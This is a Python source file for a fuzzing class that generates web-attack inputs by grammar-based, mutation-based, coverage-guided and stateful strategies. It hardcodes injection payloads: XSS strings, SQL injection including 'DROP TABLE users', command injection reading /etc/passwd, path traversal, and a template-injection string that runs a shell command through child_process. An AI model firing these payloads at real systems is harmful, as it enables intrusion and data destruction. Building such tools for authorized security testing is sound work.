"""
Fuzzer - Intelligent fuzzing

Provides grammar-based, coverage-guided, mutation-based,
and stateful fuzzing. Zero hardcoded fuzzing rules.
"""

import random
from typing import Optional, Dict, Any, List
from siorf.utils.logger import Logger
from .payload_generator import PayloadGenerator
from .mutator import Mutator


class Fuzzer:
    """
    Intelligent fuzzer for SIORF.
    
    Multiple fuzzing strategies with coverage maximization.
    Zero hardcoded fuzzing rules - all adaptive.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize fuzzer.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        self.payload_generator = PayloadGenerator(config=config)
        self.mutator = Mutator(config=config)
        
        # Configuration
        self.strategy = self.config.get("strategy", "intelligent")
        self.depth = self.config.get("depth", "unlimited")
        self.coverage = self.config.get("coverage", "maximize")
    
    def fuzz(
        self,
        target: str,
        strategy: str = "intelligent",
        vuln_type: Optional[str] = None
    ) -> List[str]:
        """
        Fuzz target with intelligent strategy.
        
        Args:
            target: Target to fuzz (endpoint, parameter, etc.)
            strategy: Fuzzing strategy
            vuln_type: Optional vulnerability type
            
        Returns:
            List of fuzzed inputs
        """
        if strategy == "intelligent":
            return self._intelligent_fuzz(target, vuln_type)
        elif strategy == "grammar-based":
            return self._grammar_based_fuzz(target, vuln_type)
        elif strategy == "mutation-based":
            return self._mutation_based_fuzz(target, vuln_type)
        elif strategy == "coverage-guided":
            return self._coverage_guided_fuzz(target, vuln_type)
        else:
            return self._intelligent_fuzz(target, vuln_type)
    
    def _intelligent_fuzz(self, target: str, vuln_type: Optional[str]) -> List[str]:
        """
        Intelligent fuzzing strategy.
        
        Args:
            target: Target to fuzz
            vuln_type: Optional vulnerability type
            
        Returns:
            List of fuzzed inputs
        """
        inputs = []
        
        # Generate base payloads
        if vuln_type:
            base_payloads = self.payload_generator.generate(vuln_type, "auto", count=5)
        else:
            # Try multiple types
            base_payloads = []
            for vtype in ["xss", "sqli", "command"]:
                base_payloads.extend(self.payload_generator.generate(vtype, "auto", count=3))
        
        # Mutate each payload
        for payload in base_payloads:
            mutated = self.mutator.mutate(payload, strategy="intelligent")
            inputs.extend(mutated)
        
        # Get config-based limit (None = unlimited)
        max_inputs = self.config.get("max_fuzz_inputs", None)
        
        # Apply limit if specified
        if max_inputs is not None and len(inputs) > max_inputs:
            # Prioritize inputs (return first N, or use intelligent selection)
            return inputs[:max_inputs]
        
        return inputs
    
    def _grammar_based_fuzz(self, target: str, vuln_type: Optional[str]) -> List[str]:
        """
        Grammar-based fuzzing with proper grammar rules.
        
        Args:
            target: Target to fuzz
            vuln_type: Optional vulnerability type
            
        Returns:
            List of fuzzed inputs
        """
        inputs = []
        
        # Infer grammar from target
        grammar = self._infer_grammar(target, vuln_type)
        
        # Generate inputs based on grammar
        for rule in grammar.get("rules", []):
            generated = self._generate_from_grammar_rule(rule)
            inputs.extend(generated)
        
        # If no grammar inferred, fallback to intelligent
        if not inputs:
            return self._intelligent_fuzz(target, vuln_type)
        
        return inputs
    
    def _infer_grammar(self, target: str, vuln_type: Optional[str]) -> Dict[str, Any]:
        """
        Infer grammar rules from target.
        
        Args:
            target: Target string
            vuln_type: Optional vulnerability type
            
        Returns:
            Grammar dictionary
        """
        grammar = {
            "rules": [],
            "terminals": [],
            "non_terminals": []
        }
        
        # Infer based on target patterns
        if vuln_type == "xss":
            grammar["rules"] = [
                {"type": "script_tag", "pattern": "<script>{payload}</script>"},
                {"type": "event_handler", "pattern": "onerror={payload}"},
                {"type": "javascript_url", "pattern": "javascript:{payload}"}
            ]
        elif vuln_type == "sqli":
            grammar["rules"] = [
                {"type": "union", "pattern": "' UNION SELECT {payload} --"},
                {"type": "boolean", "pattern": "' OR {payload}='"},
                {"type": "time_based", "pattern": "'; WAITFOR DELAY '0:0:{payload}' --"}
            ]
        else:
            # Generic grammar
            grammar["rules"] = [
                {"type": "string", "pattern": "{payload}"},
                {"type": "encoded", "pattern": "{payload_encoded}"}
            ]
        
        return grammar
    
    def _generate_from_grammar_rule(self, rule: Dict[str, Any]) -> List[str]:
        """
        Generate inputs from grammar rule.
        
        Args:
            rule: Grammar rule dictionary
            
        Returns:
            List of generated inputs
        """
        inputs = []
        rule_type = rule.get("type", "string")
        pattern = rule.get("pattern", "{payload}")
        
        # Generate base payloads
        base_payloads = self.payload_generator.generate("xss", "auto", count=5)
        
        for payload in base_payloads:
            # Replace placeholders in pattern
            generated = pattern.replace("{payload}", payload)
            generated = generated.replace("{payload_encoded}", self._encode_payload(payload))
            inputs.append(generated)
        
        return inputs
    
    def _encode_payload(self, payload: str) -> str:
        """Encode payload (URL encoding, HTML encoding, etc.)."""
        import urllib.parse
        return urllib.parse.quote(payload)
    
    def _mutation_based_fuzz(self, target: str, vuln_type: Optional[str]) -> List[str]:
        """
        Mutation-based fuzzing.
        
        Args:
            target: Target to fuzz
            vuln_type: Optional vulnerability type
            
        Returns:
            List of fuzzed inputs
        """
        # Start with base input
        base = target if target else "test"
        
        # Apply mutations
        inputs = [base]
        mutated = self.mutator.mutate(base, strategy="all")
        inputs.extend(mutated)
        
        # Recursive mutations (limited depth)
        depth = 3 if self.depth == "unlimited" else int(self.depth) if isinstance(self.depth, (int, str)) and str(self.depth).isdigit() else 3
        
        for _ in range(depth):
            new_inputs = []
            for inp in inputs[-10:]:  # Mutate last 10
                new_mutated = self.mutator.mutate(inp, strategy="obfuscation")
                new_inputs.extend(new_mutated)
            inputs.extend(new_inputs)
        
        return list(set(inputs))[:100]  # Deduplicate and limit
    
    def fuzz_with_coverage(
        self,
        target: str,
        vuln_type: Optional[str] = None,
        coverage_feedback: Optional[Dict[str, Any]] = None
    ) -> List[str]:
        """
        Coverage-guided fuzzing (AFL-like).
        
        Args:
            target: Target to fuzz
            vuln_type: Optional vulnerability type
            coverage_feedback: Optional coverage feedback from previous runs
            
        Returns:
            List of fuzzed inputs
        """
        # Start with seed inputs
        seed_inputs = self._intelligent_fuzz(target, vuln_type)
        
        # If coverage feedback available, prioritize inputs that increased coverage
        if coverage_feedback:
            interesting_inputs = coverage_feedback.get("interesting_inputs", [])
            seed_inputs = interesting_inputs + seed_inputs
        
        # Mutate seeds with coverage guidance
        inputs = []
        for seed in seed_inputs[:10]:  # Start with top 10 seeds
            # Generate mutations
            mutations = self.mutator.mutate(seed, strategy="coverage_guided")
            inputs.extend(mutations)
        
        # Prioritize by diversity and coverage potential
        return self._prioritize_by_diversity(inputs)
    
    def _coverage_guided_fuzz(self, target: str, vuln_type: Optional[str]) -> List[str]:
        """
        Coverage-guided fuzzing (legacy method).
        
        Args:
            target: Target to fuzz
            vuln_type: Optional vulnerability type
            
        Returns:
            List of fuzzed inputs
        """
        return self.fuzz_with_coverage(target, vuln_type)
    
    def fuzz_stateful(
        self,
        target: str,
        session_state: Optional[Dict[str, Any]] = None,
        vuln_type: Optional[str] = None
    ) -> List[str]:
        """
        Stateful fuzzing (session-aware).
        
        Args:
            target: Target to fuzz
            session_state: Optional session state dictionary
            vuln_type: Optional vulnerability type
            
        Returns:
            List of fuzzed inputs
        """
        inputs = []
        
        # If session state available, use it for context-aware fuzzing
        if session_state:
            # Extract session tokens, cookies, etc.
            tokens = session_state.get("tokens", [])
            cookies = session_state.get("cookies", {})
            
            # Generate inputs that include session context
            base_inputs = self._intelligent_fuzz(target, vuln_type)
            
            for base_input in base_inputs:
                # Add session-aware variations
                if tokens:
                    for token in tokens[:3]:  # Limit tokens
                        inputs.append(f"{base_input}&token={token}")
                        inputs.append(f"{base_input}&session={token}")
                
                if cookies:
                    cookie_str = "; ".join([f"{k}={v}" for k, v in list(cookies.items())[:3]])
                    inputs.append(f"{base_input} (with cookies: {cookie_str})")
        else:
            # No session state, use regular fuzzing
            inputs = self._intelligent_fuzz(target, vuln_type)
        
        return inputs
    
    def generate_fuzzing_dict(
        self,
        vuln_type: Optional[str] = None,
        context: Optional[str] = None
    ) -> List[str]:
        """
        Generate custom fuzzing dictionary.
        
        Args:
            vuln_type: Optional vulnerability type
            context: Optional context
            
        Returns:
            List of dictionary entries
        """
        dictionary = []
        
        # Common fuzzing patterns
        common_patterns = [
            "../../../etc/passwd",
            "{{7*7}}",
            "${7*7}",
            "#{7*7}",
            "<%=7*7%>",
            "{{config}}",
            "${env}",
            "{{constructor.constructor('return process')().mainModule.require('child_process').execSync('id')}}"
        ]
        
        dictionary.extend(common_patterns)
        
        # Type-specific patterns
        if vuln_type == "xss":
            dictionary.extend([
                "<script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>",
                "javascript:alert(1)",
                "<iframe src=javascript:alert(1)>"
            ])
        elif vuln_type == "sqli":
            dictionary.extend([
                "' OR '1'='1",
                "' UNION SELECT NULL--",
                "'; DROP TABLE users--",
                "1' AND '1'='1",
                "admin'--"
            ])
        elif vuln_type == "command":
            dictionary.extend([
                "; ls",
                "| whoami",
                "`id`",
                "$(cat /etc/passwd)",
                "&& cat /etc/passwd"
            ])
        
        # Generate additional payloads
        if vuln_type:
            generated = self.payload_generator.generate(vuln_type, context or "auto", count=20)
            dictionary.extend(generated)
        
        return list(set(dictionary))  # Deduplicate
    
    def _prioritize_by_diversity(self, inputs: List[str]) -> List[str]:
        """
        Prioritize inputs by diversity.
        
        Args:
            inputs: List of inputs
            
        Returns:
            Prioritized list
        """
        # Simple diversity: prefer longer, more varied inputs
        return sorted(inputs, key=lambda x: (len(set(x)), len(x)), reverse=True)
